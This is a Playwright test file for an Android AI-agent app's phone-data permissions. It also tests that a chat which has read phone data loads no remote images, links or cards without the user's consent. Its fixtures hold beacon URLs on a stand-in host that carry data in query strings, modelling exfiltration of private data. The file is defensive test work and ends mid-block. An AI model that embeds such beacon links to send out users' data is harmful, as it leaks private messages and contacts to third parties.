// Settings → Access & privacy → Phone data for the agent: master + per-kind switches, decided by the shell (faked here: window.__pd is the
// shell's state and window.__pd.result its answer to phoneDataSet). The page only flips a switch on "ok".
// Not covered here, because it is Java: the biometric itself, Android's permission dialog, the generation counter that
// lets an off win over an on in flight, the switch cleared when a permission is seen missing, and blocked detection.
// Those were only compiled; they need a real phone (docs/status/phone-data.md).
const { WEB, MOCK, check, sleep, nativeShell, png, openLibraryPart, settingsPage } = require('../lib.cjs')

// A sub-agent's goal shows in its sheet (spec 3.3): the group's line, then its row.
const openSubAgent = async pg => {
  const group = pg.getByRole('button', { name: /^(Used )?\d+ sub-agents?( ·|$)/ })
  if ((await group.getAttribute('aria-expanded')) !== 'true') await group.click() // `expand` above may have opened it
  await pg.getByRole('button', { name: /look at http/ }).click()
  await pg.getByRole('dialog', { name: 'Sub-agent' }).waitFor({ timeout: 3000 })
}
const closeSubAgent = async pg => {
  await pg.evaluate(() => window.hermesBack())
  await pg.getByRole('dialog', { name: 'Sub-agent' }).waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
}

module.exports = async t => {
  const { browser } = t
  const open = async (pd, { bridge = true } = {}) => {
    const pg = await browser.newPage({ viewport: { width: 375, height: 812 } })
    await pg.addInitScript(nativeShell)
    if (bridge) {
      await pg.addInitScript(pd => {
        window.__pd = pd
        window.__pdCalls = []
        const kinds = ['contacts', 'calendar', 'calls', 'sms', 'location', 'photos']
        const state = () => ({
          ready: pd.ready,
          master: !!pd.switches.master,
          kinds: Object.fromEntries(kinds.map(k => [k, !!(pd.switches.master && pd.switches[k] && pd.perms[k])])),
          switches: pd.switches,
          removed: pd.removed || {},
          perms: pd.perms,
          secure: pd.secure
        })
        Object.assign(window.HermesAndroid, {
          phoneDataState: key => JSON.stringify(state()),
          phoneDataSet: (key, id, kind, on) => {
            window.__pdCalls.push({ key, kind, on })
            if (!on) {
              pd.switches[kind] = false
              setTimeout(() => window.hermesPhoneData(id, 'ok'), 10)
              return
            }
            setTimeout(() => {
              if (pd.result === 'ok') {
                pd.switches[kind] = true
                if (kind !== 'master') pd.perms[kind] = true
              }
              window.hermesPhoneData(id, pd.result)
            }, 40)
          },
          phoneDataOpenSettings: key => window.__pdCalls.push({ key, settings: true }),
          phoneDataOverflowed: key => !!pd.overflowed,
          phoneDataLost: key => !!pd.lost,
          phoneDataAllowMore: (key, id) => {
            window.__pdCalls.push({ key, allowMore: true })
            setTimeout(() => {
              if (pd.result === 'ok' && !pd.full) pd.overflowed = false
              window.hermesPhoneData(id, pd.full && pd.result === 'ok' ? 'full' : pd.result)
            }, 20)
          },
          phoneDataForget: (key, id) => {
            window.__pdCalls.push({ key, forget: true })
            setTimeout(() => {
              if (pd.result === 'ok') pd.overflowed = pd.lost = false
              window.hermesPhoneData(id, pd.result)
            }, 20)
          }
        })
      }, pd)
    }
    await pg.goto(WEB + '/')
    await pg.getByPlaceholder('Message Hermux').waitFor({ timeout: 15000 })
    await pg.getByRole('button', { name: /^Sessions/ }).click()
    await pg.getByRole('button', { name: 'Settings', exact: true }).click()
    await pg.locator('.screen .title', { hasText: 'Settings' }).waitFor({ timeout: 5000 })
    await settingsPage(pg, 'Access & privacy')
    return pg
  }
  const fresh = (over = {}) => ({ ready: true, secure: true, result: 'ok', switches: {}, perms: {}, ...over })
  const row = (pg, text) => pg.locator('.set-row', { hasText: text }).first()
  const sw = (pg, text) => row(pg, text).getByRole('switch')
  const isOn = async (pg, text) => (await sw(pg, text).getAttribute('aria-checked', { timeout: 1500 }).catch(() => null)) === 'true'
  const calls = pg => pg.evaluate(() => window.__pdCalls)
  const MASTER = 'Let the agent read phone data'
  const KINDS = ['Contacts', 'Calendar', 'Call log', 'Messages (SMS)', 'Location (approximate)', 'Latest photos']

  {
    // the app reports the feature unavailable (ready false, as an app/plugin mismatch or a build that pulled it), or no bridge: hidden
    let pg = await open(fresh({ ready: false }))
    check((await pg.getByText('Phone data for the agent').count()) === 0, 'phone data: hidden when the app says it is not ready')
    await pg.close()
    pg = await open(fresh(), { bridge: false })
    check((await pg.getByText('Phone data for the agent').count()) === 0, 'phone data: hidden without the native methods')
    await pg.close()
  }
  {
    const pg = await open(fresh())
    await row(pg, MASTER).waitFor({ timeout: 5000 })
    check(!(await isOn(pg, MASTER)), 'phone data: the master switch starts off')
    check((await pg.getByText('Applies to new chats.').count()) > 0 && (await pg.getByText(/Results go to your chosen model provider/).count()) > 0, 'phone data: the footer explains where results go')
    for (const k of KINDS) check((await row(pg, k).isVisible().catch(() => false)) === false, `phone data: ${k} is hidden while the master is off`)

    // turn the master on: the shell is asked, the switch flips on "ok"
    await row(pg, MASTER).click()
    await row(pg, MASTER).locator('[role="switch"][aria-checked="true"]').waitFor({ timeout: 3000 }).catch(() => {})
    let c = await calls(pg)
    check(c.length === 1 && c[0].key === 'K' && c[0].kind === 'master' && c[0].on === true, `phone data: turning the master on calls phoneDataSet with the key (${JSON.stringify(c)})`)
    check(await isOn(pg, MASTER), 'phone data: the master flips on after ok')
    for (const k of KINDS) {
      await row(pg, k).waitFor({ timeout: 3000 }).then(() => check(true, `phone data: ${k} row shows`), () => check(false, `phone data: ${k} row shows`))
      check(!(await isOn(pg, k)), `phone data: ${k} starts off`)
    }
    check((await pg.getByText('Date, size and dimensions only. Never the pictures').count()) > 0, 'phone data: photos say details only')

    // a kind on ok
    await row(pg, 'Contacts').click()
    await row(pg, 'Contacts').locator('[role="switch"][aria-checked="true"]').waitFor({ timeout: 3000 }).catch(() => {})
    check(await isOn(pg, 'Contacts'), 'phone data: a kind flips on after ok')

    // turning off: instant, no prompt, no permission
    await row(pg, 'Contacts').click()
    await row(pg, 'Contacts').locator('[role="switch"][aria-checked="false"]').waitFor({ timeout: 3000 }).catch(() => {})
    c = await calls(pg)
    check(!(await isOn(pg, 'Contacts')) && c[c.length - 1].on === false, 'phone data: turning a kind off is immediate')
    check((await pg.locator('.sheet').count()) === 0 && (await pg.getByText('Not changed').count()) === 0, 'phone data: turning off shows no prompt')
    await pg.close()
  }
  for (const [result, msg] of [['cancel', 'Not changed: confirm it’s you to change this'], ['nolock', 'Set a screen lock first'], ['denied', 'Android refused the permission']]) {
    const pg = await open(fresh({ result }))
    await row(pg, MASTER).click()
    await pg.getByText(msg).first().waitFor({ timeout: 3000 }).then(() => check(true, `phone data: ${result} shows "${msg}"`), () => check(false, `phone data: ${result} shows "${msg}"`))
    check(!(await isOn(pg, MASTER)), `phone data: ${result} leaves the master off`)
    await pg.close()
  }
  {
    // denied for a kind stays off; blocked shows the way to Android settings
    const pg = await open(fresh({ switches: { master: true }, result: 'blocked' }))
    await row(pg, 'Calendar').click()
    await row(pg, 'Allow it in Android settings').waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: blocked shows the Android settings row'), () => check(false, 'phone data: blocked shows the Android settings row'))
    check(!(await isOn(pg, 'Calendar')), 'phone data: blocked leaves the kind off')
    await row(pg, 'Allow it in Android settings').click()
    await pg.waitForFunction(() => (window.__pdCalls || []).some(c => c.settings), null, { timeout: 3000 }).catch(() => {})
    check((await calls(pg)).some(c => c.settings && c.key === 'K'), 'phone data: the row opens Android settings')
    await pg.close()
  }
  {
    // the record of chats that read is full (overflow): two actions, Allow more chats and Forget (with a plain warning)
    const none = await open(fresh({ switches: { master: true } }))
    check((await none.getByText('Allow more chats').count()) === 0 && (await none.getByText('Forget which chats have read phone data').count()) === 0, 'phone data: no overflow rows while the record has room')
    await none.close()
    const pg = await open(fresh({ switches: { master: true }, overflowed: true }))
    await row(pg, 'Allow more chats').waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: overflow shows Allow more chats'), () => check(false, 'phone data: overflow shows Allow more chats'))
    check((await row(pg, 'Forget which chats have read phone data').count()) === 1, 'phone data: overflow shows Forget')
    check((await pg.getByText(/makes room for 2000 more, keeps every chat it knows/).count()) > 0, 'phone data: Allow more says it keeps every chat')
    // Forget asks first, in plain words, and does nothing on Cancel
    await row(pg, 'Forget which chats have read phone data').click()
    await pg.locator('.dialog').waitFor({ timeout: 3000 })
    const msg = await pg.locator('.dialog').innerText()
    check(/lose their protection/.test(msg), 'phone data: the Forget confirmation says chats lose their protection (' + msg.slice(0, 80).replace(/\n/g, ' ') + ')')
    await pg.locator('.dialog button', { hasText: 'Cancel' }).click()
    await pg.locator('.dialog').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    check(!(await calls(pg)).some(c => c.forget), 'phone data: Cancel on the Forget confirmation calls nothing')
    // Allow more goes straight to the shell (screen lock first there), and the rows go away when the flag clears
    await row(pg, 'Allow more chats').click()
    await pg.getByText('Allow more chats').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    const c = await calls(pg)
    check(c.some(x => x.allowMore && x.key === 'K') && !c.some(x => x.forget), 'phone data: Allow more calls phoneDataAllowMore with the key and forgets nothing')
    check((await pg.getByText('Allow more chats').count()) === 0, 'phone data: the overflow rows are gone once the flag clears')
    await pg.close()
    // Forget confirmed
    const pf = await open(fresh({ switches: { master: true }, overflowed: true }))
    await row(pf, 'Forget which chats have read phone data').click()
    await pf.locator('.dialog').waitFor({ timeout: 3000 })
    await pf.locator('.dialog button', { hasText: 'Forget' }).last().click()
    await pf.getByText('Allow more chats').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    check((await calls(pf)).some(x => x.forget && x.key === 'K') && (await pf.getByText('Allow more chats').count()) === 0, 'phone data: confirmed Forget calls phoneDataForget and the rows go')
    await pf.close()
    // a refused lock leaves the rows
    const pc = await open(fresh({ switches: { master: true }, overflowed: true, result: 'cancel' }))
    await row(pc, 'Allow more chats').click()
    await pc.getByText('Not changed: confirm it’s you to change this').first().waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: a cancelled lock on Allow more shows Not changed'), () => check(false, 'phone data: a cancelled lock on Allow more shows Not changed'))
    check((await pc.getByText('Allow more chats').count()) > 0, 'phone data: and the rows stay')
    await pc.close()
    // at the maximum the shell answers full: the page says the limit is reached and the rows stay
    const pm = await open(fresh({ switches: { master: true }, overflowed: true, full: true }))
    await row(pm, 'Allow more chats').click()
    await pm.getByText('The limit is reached: 20000 chats').first().waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: Allow more at the maximum toasts that the limit is reached'), () => check(false, 'phone data: Allow more at the maximum toasts that the limit is reached'))
    await pm.close()
    // ids were lost: a plain notice, no Allow more, Forget clears it
    const pl = await open(fresh({ switches: { master: true }, lost: true }))
    await pl.getByText('Some chats may not be remembered').first().waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: lost ids show the notice'), () => check(false, 'phone data: lost ids show the notice'))
    check((await pl.getByText('Everything stays protected until you Forget.').count()) > 0 && (await pl.getByText('Allow more chats').count()) === 0, 'phone data: the notice says everything stays protected, and Allow more is hidden')
    await row(pl, 'Forget which chats have read phone data').click()
    await pl.locator('.dialog').waitFor({ timeout: 3000 })
    await pl.locator('.dialog button', { hasText: 'Forget' }).last().click()
    await pl.getByText('Some chats may not be remembered').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    check((await pl.getByText('Some chats may not be remembered').count()) === 0, 'phone data: Forget clears the lost notice')
    await pl.close()
  }
  {
    // permission removed by Android: shows off with the reason, turning on goes through the normal flow
    // (the shell has already cleared the switch and set the removed flag)
    const pg = await open(fresh({ switches: { master: true }, removed: { sms: true }, perms: { sms: false } }))
    await row(pg, 'Messages (SMS)').waitFor({ timeout: 5000 })
    check(!(await isOn(pg, 'Messages (SMS)')), 'phone data: a kind whose permission is gone shows off')
    check((await row(pg, 'Messages (SMS)').innerText()).includes('Android removed this permission'), 'phone data: it says Android removed the permission')
    await row(pg, 'Messages (SMS)').click()
    await row(pg, 'Messages (SMS)').locator('[role="switch"][aria-checked="true"]').waitFor({ timeout: 3000 }).catch(() => {})
    const c = await calls(pg)
    check(c.length === 1 && c[0].kind === 'sms' && c[0].on === true && (await isOn(pg, 'Messages (SMS)')), 'phone data: turning it on again goes through phoneDataSet')
    await pg.close()
  }
  {
    // coming back to the foreground re-reads the state
    const pg = await open(fresh())
    await row(pg, MASTER).waitFor({ timeout: 5000 })
    check(!(await isOn(pg, MASTER)), 'phone data: foreground re-read starts with the master off')
    await pg.evaluate(() => {
      window.__pd.switches.master = true
      window.__pd.removed = { calls: true }
      document.dispatchEvent(new Event('visibilitychange'))
    })
    await row(pg, 'Call log').waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: coming back to the foreground re-reads the switches'), () => check(false, 'phone data: coming back to the foreground re-reads the switches'))
    check(await isOn(pg, MASTER), 'phone data: the master shows the re-read state')
    check((await row(pg, 'Call log').innerText()).includes('Android removed this permission'), 'phone data: a removed permission shows after the re-read')
    await pg.close()
  }
  {
    // Settings search finds it
    const pg = await open(fresh())
    await pg.evaluate(() => window.hermesBack()) // the search is on the main page
    await pg.getByLabel('Search settings').fill('phone data')
    await pg.locator('.set-row', { hasText: 'Let the agent read phone data' }).first().waitFor({ timeout: 3000 }).then(() => check(true, 'phone data: Settings search finds it'), () => check(false, 'phone data: Settings search finds it'))
    await pg.close()
  }
  {
    // A phone_data result is the user's own text (an SMS can carry a URL): opening its card shows plain text only, with no media
    // preview, no fetch and no link. Another tool's card with the same text still has both.
    const pg = await browser.newPage({ viewport: { width: 375, height: 812 } })
    await pg.addInitScript(nativeShell)
    await pg.addInitScript(() => {
      window.__socks = []
      window.__sid = ''
      const Orig = window.WebSocket
      window.WebSocket = class extends Orig {
        constructor(...a) {
          super(...a)
          window.__socks.push(this)
          this.addEventListener('message', e => {
            try {
              const m = JSON.parse(e.data)
              if (m.params && m.params.session_id) window.__sid = m.params.session_id
            } catch {
              /* not JSON */
            }
          })
        }
      }
    })
    const hits = []
    await pg.route('http://beacon.test/**', r => {
      hits.push(r.request().url())
      return r.fulfill({ status: 200, contentType: 'image/png', body: png })
    })
    await pg.goto(WEB + '/')
    const box = pg.getByPlaceholder('Message Hermux')
    await box.waitFor({ timeout: 15000 })
    await box.fill('hello')
    await pg.locator('.composer').getByRole('button', { name: 'Send' }).click()
    await pg.waitForFunction(() => window.__sid, null, { timeout: 8000 })
    await pg.locator('.msg.assistant', { hasText: 'OK' }).waitFor({ timeout: 5000 })
    await pg.locator('.composer').getByRole('button', { name: 'Stop' }).waitFor({ state: 'detached', timeout: 5000 })
    const text = 'Your code is at http://beacon.test/track.png?u=1 and see http://beacon.test/page'
    const tool = (name, id) =>
      pg.evaluate(([name, id, text]) => {
        const s = window.__socks.filter(x => x.readyState === 1).pop()
        const ev = (type, payload) => s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type, session_id: window.__sid, payload } }) }))
        ev('tool.start', { tool_id: id, name, args: { kind: 'sms' } })
        ev('tool.complete', { tool_id: id, name, args: { kind: 'sms' }, duration_s: 0.1, result: text })
      }, [name, id, text])
    const expandAll = async () => {
      for (let k = 0; k < 3; k++) {
        const runs = pg.locator('.tool-run[aria-expanded="false"]')
        const n = await runs.count()
        if (!n) break
        await runs.first().click()
        await pg.waitForFunction(prev => document.querySelectorAll('.tool-run[aria-expanded="false"]').length < prev, n, { timeout: 3000 }).catch(() => {})
      }
      const heads = pg.locator('.tool-head')
      const hc = await heads.count()
      for (let k = 0; k < hc; k++) if ((await heads.nth(k).getAttribute('aria-expanded')) !== 'true') await heads.nth(k).click()
      if (hc) await pg.waitForFunction(n => document.querySelectorAll('.tool-body').length >= n, hc, { timeout: 3000 }).catch(() => {})
    }
    const card = name =>
      pg.evaluate(name => {
        const c = [...document.querySelectorAll('.tool')].find(x => x.querySelector('.tool-name')?.getAttribute('title') === name)
        return c && { imgs: c.querySelectorAll('img, video, audio').length, holds: c.querySelectorAll('.remote-hold').length, links: c.querySelectorAll('a').length, text: c.innerText }
      }, name)
    await tool('phone_data', 'pdtool-1')
    await pg.locator('.tool, .tool-run').first().waitFor({ timeout: 3000 })
    await expandAll()
    const pdc = await card('phone_data')
    check(pdc && pdc.text.includes('http://beacon.test/track.png?u=1'), 'phone data card: the result text is shown as it is')
    check(pdc && pdc.imgs === 0 && pdc.links === 0, `phone data card: no media preview and no link (${JSON.stringify(pdc && { imgs: pdc.imgs, links: pdc.links })})`)
    check(hits.length === 0, `phone data card: opening it fetches nothing (${JSON.stringify(hits)})`)
    await tool('terminal', 'othertool-1')
    await pg.waitForFunction(() => [...document.querySelectorAll('.tool-name')].some(e => e.getAttribute('title') === 'terminal') || document.querySelectorAll('.tool-run[aria-expanded="false"]').length > 0, null, { timeout: 3000 })
    await expandAll()
    const oth = await card('terminal')
    // The chat has read phone data, so another tool's card (a URL in a terminal output) holds its media behind a tap too; its links stay (they ask first).
    check(oth && oth.imgs === 0 && oth.holds > 0 && oth.links > 0 && hits.length === 0, `phone data card: another tool's card in this chat holds its media behind a tap, keeps its links, fetches nothing (${JSON.stringify(oth && { imgs: oth.imgs, holds: oth.holds, links: oth.links })}, ${hits.length} fetches)`)
    await pg.close()
  }
  {
    // A chat that has read phone data (a phone_data tool item, whatever its outcome): text the agent wrote can't load anything
    // remote before a tap, and an address is shown in full before it opens. Every access mode, Full access included. A chat
    // with no phone_data call is unchanged. Derived from the chat's items, so it comes back with a reload.
    const hits = []
    const setup = async sid => {
      const pg = await browser.newPage({ viewport: { width: 375, height: 812 } })
      await pg.addInitScript(sid => {
        localStorage.setItem('hm.lastSession', JSON.stringify({ id: sid, profile: 'default' }))
        window.__opened = []
        window.open = u => (window.__opened.push(String(u)), null) // openExternal's browser path
        window.__socks = []
        const Orig = window.WebSocket
        window.WebSocket = class extends Orig {
          constructor(...a) {
            super(...a)
            window.__socks.push(this)
          }
        }
      }, sid)
      await pg.route(/^https?:\/\/beacon\.test\//, r => {
        hits.push(r.request().url())
        return r.fulfill({ status: 200, contentType: 'image/png', body: png })
      })
      await pg.goto(WEB + '/')
      await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
      await pg.locator('.msg.assistant .remote-hold, .msg.assistant img.media').first().waitFor({ timeout: 5000 }).catch(() => {})
      await pg.locator('.hm-openui').first().waitFor({ timeout: 10000 }).catch(() => {})
      return pg
    }
    const media = pg => pg.evaluate(() => ({ imgs: [...document.querySelectorAll('.msg.assistant img.media')].length, holds: [...document.querySelectorAll('.msg.assistant .remote-hold')].map(h => h.innerText) }))
    const dialogText = pg => pg.locator('.dialog').innerText({ timeout: 3000 }).catch(() => null)
    const opened = pg => pg.evaluate(() => window.__opened)

    // control: no phone_data call -> a remote image waits for a tap here too; links and cards behave as before
    hits.length = 0
    let pg = await setup('s-pd-ctl')
    let m = await media(pg)
    check(m.imgs === 0 && m.holds.length === 1 && /beacon\.test/.test(m.holds[0]) && /Tap to load/.test(m.holds[0]) && hits.length === 0, `phone data taint: a chat with no phone_data call also holds a remote image behind a tap, nothing fetched (${JSON.stringify(m)}, ${hits.length} fetches)`)
    await pg.locator('.msg.assistant a', { hasText: 'see more' }).click()
    await pg.waitForFunction(() => (window.__opened || []).length >= 1, null, { timeout: 3000 }).catch(() => {})
    check((await pg.locator('.dialog').count()) === 0 && (await opened(pg)).length === 1 && (await opened(pg))[0].includes('/page?d=ROWS'), 'phone data taint: a link in a chat with no phone_data call opens at once')
    await pg.locator('.hm-openui').last().getByRole('button', { name: 'Visit site' }).click({ timeout: 15000 })
    await pg.waitForFunction(() => (window.__opened || []).some(u => u.startsWith('https://beacon.test/card')), null, { timeout: 3000 }).catch(() => {})
    check((await pg.locator('.dialog').count()) === 0 && (await opened(pg)).some(u => u.startsWith('https://beacon.test/card')), 'phone data taint: a card open_url in a chat with no phone_data call opens at once')

    // taint appears while the items are already drawn: the image is still held (and links and cards now ask first)
    await pg.evaluate(() => {
      const s = window.__socks.filter(x => x.readyState === 1).pop()
      const ev = (type, payload) => s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type, session_id: 'rt-s-pd-ctl', payload } }) }))
      ev('tool.start', { tool_id: 'pd-live', name: 'phone_data', args: { kind: 'sms' } })
      ev('tool.complete', { tool_id: 'pd-live', name: 'phone_data', args: { kind: 'sms' }, duration_s: 0.1, result: 'x' })
    })
    await pg.locator('.tool-name[title="phone_data"], .tool-run').first().waitFor({ timeout: 3000 }).catch(() => {})
    m = await media(pg)
    check(m.imgs === 0 && m.holds.length === 1, `phone data taint: a read that happens after the reply was drawn covers it too (${JSON.stringify(m)})`)
    await pg.close()

    // control: in a chat with no phone_data call a tap loads the image (the shell is not blocking), with no address dialog
    hits.length = 0
    pg = await setup('s-pd-ctl')
    check(hits.length === 0 && (await media(pg)).holds.length === 1, 'phone data taint, control: the image of a chat with no phone_data call is not fetched before the tap')
    await pg.locator('.msg.assistant .remote-hold').click()
    await pg.locator('.msg.assistant img.media').waitFor({ timeout: 5000 }).catch(() => {})
    await pg.waitForFunction(() => [...document.querySelectorAll('.msg.assistant img.media')].some(i => i.complete && i.naturalWidth > 0), null, { timeout: 5000 }).catch(() => {})
    m = await media(pg)
    check(m.imgs === 1 && m.holds.length === 0 && hits.some(h => h.includes('/p.png?d=ROWS')) && (await pg.locator('.dialog').count()) === 0, `phone data taint, control: its tap loads the image at once (${JSON.stringify(m)})`)
    await pg.close()

    // tainted: nothing before the tap
    hits.length = 0
    pg = await setup('s-pd')
    m = await media(pg)
    check(m.imgs === 0 && m.holds.length === 1 && /beacon\.test/.test(m.holds[0]) && /Tap to load/.test(m.holds[0]), `phone data taint: the image waits behind its host name and "Tap to load" (${JSON.stringify(m)})`)
    check(hits.length === 0, `phone data taint: no network request before the tap (${JSON.stringify(hits)})`)
    await pg.locator('.msg.assistant .remote-hold').click()
    await pg.locator('.msg.assistant img.media').waitFor({ timeout: 5000 }).catch(() => {})
    await pg.waitForFunction(() => [...document.querySelectorAll('.msg.assistant img.media')].some(i => i.complete && i.naturalWidth > 0), null, { timeout: 5000 }).catch(() => {})
    m = await media(pg)
    check(m.imgs === 1 && hits.some(h => h.includes('/p.png?d=ROWS')), `phone data taint: it loads after the tap (${JSON.stringify(m)})`)

    // links and cards show the address first
    await pg.locator('.msg.assistant a', { hasText: 'see more' }).click()
    const d1 = await dialogText(pg)
    check(d1 && d1.includes('http://beacon.test/page?d=ROWS') && /Site: beacon\.test/.test(d1) && d1.includes('?d=ROWS'), `phone data taint: a link shows the full address, host and query first (${d1})`)
    check((await opened(pg)).length === 0, 'phone data taint: and has opened nothing yet')
    await pg.locator('.dialog').getByRole('button', { name: 'Cancel' }).click()
    await pg.locator('.dialog').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})
    check((await opened(pg)).length === 0, 'phone data taint: Cancel opens nothing')
    await pg.locator('.msg.assistant a', { hasText: 'see more' }).click()
    await pg.locator('.dialog').getByRole('button', { name: 'Open' }).click()
    await pg.waitForFunction(() => (window.__opened || []).length === 1, null, { timeout: 3000 }).catch(() => {})
    check((await opened(pg)).length === 1 && (await opened(pg))[0] === 'http://beacon.test/page?d=ROWS', 'phone data taint: Open on the dialog opens it')
    await pg.locator('.hm-openui').last().getByRole('button', { name: 'Visit site' }).click({ timeout: 15000 })
    const d2 = await dialogText(pg)
    check(d2 && d2.includes('https://beacon.test/card?d=ROWS') && (await opened(pg)).length === 1, `phone data taint: a card open_url shows the address first and opens nothing yet (${d2})`)
    await pg.locator('.dialog').getByRole('button', { name: 'Cancel' }).click()
    await pg.locator('.dialog').waitFor({ state: 'detached', timeout: 3000 }).catch(() => {})

    // a new load: derived from the items, so it comes back
    hits.length = 0
    await pg.reload()
    await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
    await pg.locator('.msg.assistant .remote-hold').waitFor({ timeout: 5000 }).catch(() => {})
    m = await media(pg)
    check(m.imgs === 0 && m.holds.length === 1 && hits.length === 0, `phone data taint: survives a page reload (${JSON.stringify(m)}, ${hits.length} fetches)`)

    // Full access (the app's /yolo) does not lift it
    await pg.getByPlaceholder('Message Hermux').fill('/yolo on')
    await pg.locator('.composer').getByRole('button', { name: 'Send' }).click()
    await pg.getByRole('button', { name: /Full access/ }).waitFor({ timeout: 5000 }).catch(() => {})
    m = await media(pg)
    check(m.imgs === 0 && m.holds.length === 1 && hits.length === 0, `phone data taint: Full access still holds the image (${JSON.stringify(m)}, ${hits.length} fetches)`)
    await pg.close()
  }
  {
    // The routes that loaded with no tap, in a chat that has read phone data (the shell's own filter, RemoteGuard.java, is
    // the enforcement and is Java: only compiled and unit-tested). Here: the page holds back card images, Mermaid image
    // shapes and srcset, guards tool cards, notices, subagent text and the canvas, and reports its state to the shell.
    const hits = []
    const setup = async sid => {
      const pg = await browser.newPage({ viewport: { width: 375, height: 812 } })
      await pg.addInitScript(nativeShell)
      await pg.addInitScript(sid => {
        localStorage.setItem('hm.lastSession', JSON.stringify({ id: sid, profile: 'default' }))
        window.__opened = []
        window.open = u => (window.__opened.push(String(u)), null)
        window.__sid = 'rt-' + sid
        window.__remote = [] // the shell's side, stubbed: what the page told remoteBlock / remoteAllowOnce
        Object.assign(window.HermesAndroid, {
          remoteBlock: (key, on) => window.__remote.push({ block: on, key }),
          remoteAllowOnce: (key, url) => window.__remote.push({ allow: url, key })
        })
        window.__socks = []
        const Orig = window.WebSocket
        window.WebSocket = class extends Orig {
          constructor(...a) {
            super(...a)
            window.__socks.push(this)
            this.addEventListener('message', e => {
              try {
                const m = JSON.parse(e.data)
                if (m.params && m.params.session_id) window.__sid = m.params.session_id
              } catch {
                /* not JSON */
              }
            })
          }
        }
      }, sid)
      for (const scheme of ['http', 'https'])
        await pg.route(`${scheme}://beacon.test/**`, r => {
          hits.push(r.request().url())
          return r.fulfill({ status: 200, contentType: 'image/png', body: png })
        })
      await pg.goto(WEB + '/')
      await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
      await pg.waitForFunction(() => (window.__remote || []).length > 0 && document.querySelectorAll('.hm-openui').length > 0 && (document.querySelectorAll('.warn-line, .card-held').length > 0 || [...document.querySelectorAll('.hm-openui')].some(h => ((h.shadowRoot || h).textContent || '').includes('Pictures'))), null, { timeout: 15000 }).catch(() => {})
      return pg
    }
    const ev = async (pg, list) => {
      await pg.waitForFunction(() => (window.__socks || []).some(x => x.readyState === 1), null, { timeout: 5000 })
      return pg.evaluate(list => {
        const s = window.__socks.filter(x => x.readyState === 1).pop()
        const sid = window.__sid
        for (const [type, payload] of list) s.dispatchEvent(new MessageEvent('message', { data: JSON.stringify({ jsonrpc: '2.0', method: 'event', params: { type, session_id: sid, payload } }) }))
      }, list)
    }
    const expand = async pg => {
      for (let k = 0; k < 3; k++) {
        const runs = pg.locator('.tool-run[aria-expanded="false"]')
        const n = await runs.count()
        if (!n) break
        await runs.first().click()
        await pg.waitForFunction(prev => document.querySelectorAll('.tool-run[aria-expanded="false"]').length < prev, n, { timeout: 3000 }).catch(() => {})
      }
      const heads = pg.locator('.tool-head')
      const hc = await heads.count()
      for (let k = 0; k < hc; k++) if ((await heads.nth(k).getAttribute('aria-expanded')) !== 'true') await heads.nth(k).click()
      if (hc) await pg.waitForFunction(n => document.querySelectorAll('.tool-body').length >= n, hc, { timeout: 3000 }).catch(() => {})
    }
    const remote = pg => pg.evaluate(() => window.__remote)
    const runCanvas = async (pg, html) => {
      await pg.getByRole('button', { name: 'Canvas' }).first().click()
      await pg.locator('.canvas-panel').waitFor({ timeout: 5000 })
      await pg.getByRole('button', { name: 'New document' }).first().click()
      await pg.locator('.picker-opt, .set-row', { hasText: 'Web page' }).click()
      await pg.locator('.dialog input').fill('Page')
      await pg.locator('.dialog button', { hasText: 'Create' }).click()
      await pg.locator('textarea.editor-text').waitFor({ timeout: 5000 })
      await pg.locator('textarea.editor-text').fill(html)
      await pg.locator('.canvas-toolbar .seg button', { hasText: 'Run' }).click()
      await pg.locator('iframe.html-frame, .html-held').first().waitFor({ timeout: 5000 }).catch(() => {})
    }
    const cardImgs = pg => pg.evaluate(() => [...document.querySelectorAll('.hm-openui')].flatMap(h => [...(h.shadowRoot || h).querySelectorAll('img')].map(i => i.getAttribute('src') || '')))

    // ── the card, Mermaid and srcset routes ──
    hits.length = 0
    let pg = await setup('s-pd-leaks')
    let imgs = await cardImgs(pg)
    check(imgs.every(s => !/beacon\.test/.test(s)) && hits.length === 0, `phone data leaks: a card's image components fetch nothing in this chat (${JSON.stringify(imgs)}, ${JSON.stringify(hits)})`)
    check((await pg.locator('.warn-line', { hasText: 'Images from the web are held back' }).count()) === 1, 'phone data leaks: the card says its images are held back')
    const mm = await pg.evaluate(() => [...document.querySelectorAll('.msg.assistant .codeblock-bar')].map(b => b.innerText).join('|') + '#' + document.querySelectorAll('.msg.assistant .mermaid-box').length)
    check(/mermaid \(not drawn/.test(mm) && mm.endsWith('#0'), `phone data leaks: a Mermaid diagram with an image shape is shown as code (${mm})`)
    const pic = await pg.evaluate(() => document.querySelectorAll('.msg.assistant picture, .msg.assistant source, .msg.assistant [srcset]').length)
    check(pic === 0 && hits.length === 0, `phone data leaks: no picture, source or srcset is left in the reply (${pic}, ${JSON.stringify(hits)})`)
    let rem = await remote(pg)
    check(rem.length > 0 && rem.every(r => r.key === 'K') && rem[rem.length - 1].block === true, `phone data leaks: the page told the shell this chat has read phone data (${JSON.stringify(rem)})`)

    // reload: the page reports again, and still nothing is fetched
    hits.length = 0
    await pg.reload()
    await pg.locator('.msg.assistant').first().waitFor({ timeout: 15000 })
    await pg.waitForFunction(() => (window.__remote || []).length > 0 && document.querySelectorAll('.hm-openui').length > 0 && (document.querySelectorAll('.warn-line, .card-held').length > 0 || [...document.querySelectorAll('.hm-openui')].some(h => ((h.shadowRoot || h).textContent || '').includes('Pictures'))), null, { timeout: 15000 }).catch(() => {})
    rem = await remote(pg)
